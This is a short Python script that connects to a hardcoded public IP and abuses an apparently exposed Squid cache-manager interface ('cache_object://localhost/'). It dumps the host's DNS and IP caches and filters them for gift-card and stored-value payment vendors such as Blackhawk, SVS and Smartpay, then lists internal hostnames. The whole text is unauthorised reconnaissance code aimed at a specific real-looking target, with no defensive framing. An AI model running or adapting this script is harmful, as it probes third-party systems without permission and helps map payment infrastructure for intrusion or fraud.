import socket
def mgr(what, ip='52.49.32.208', timeout=8, maxread=500000):
    s=socket.create_connection((ip,80),timeout=3); s.settimeout(timeout)
    s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n'%what).encode())
    d=b''
    while True:
        x=s.recv(65536)
        if not x: break
        d+=x
        if len(d)>maxread: break
    s.close()
    return d.split(b'\r\n\r\n',1)[1] if b'\r\n\r\n' in d else d
KW=['storedvalue','svs','dxcrg','dxrwg','wbiprod','currys','smartpay','xoxoday','tango','rewardlink','youronlinevouchers','bhn','blackhawk','wegi']
b=mgr('fqdncache'); s=b.decode('utf8','replace')
lines=[l for l in s.split('\n') if any(k in l.lower() for k in KW)]
print('fqdn lines matched:', len(lines))
for l in lines[:60]: print(l.replace('\t',' ')[:200])
b2=mgr('ipcache'); s2=b2.decode('utf8','replace')
lines2=[l for l in s2.split('\n') if any(k in l.lower() for k in KW)]
print('ipcache matched:', len(lines2))
for l in lines2[:40]: print(l.replace('\t',' ')[:200])
# also list distinct non-aws/cloudfront hostnames from fqdncache to see RG/SVS-related names
import re
hosts=set()
for l in s.split('\n'):
    m=re.match(r'\s*\d+\.\d+\.\d+\.\d+\s+\S*\s+\S+\s+\d+\s+(.+)$', l)
    if m: hosts.add(m.group(1).strip())
print('total hostnames', len(hosts))
sel=[h for h in hosts if not any(x in h for x in ['amazonaws.com','cloudfront.net','google','gstatic','akamai','fastly','azure','office','microsoft','github','slack'])]
print('nonhyperscaler:', len(sel))
for h in sorted(sel)[:80]: print(' H', h[:120])
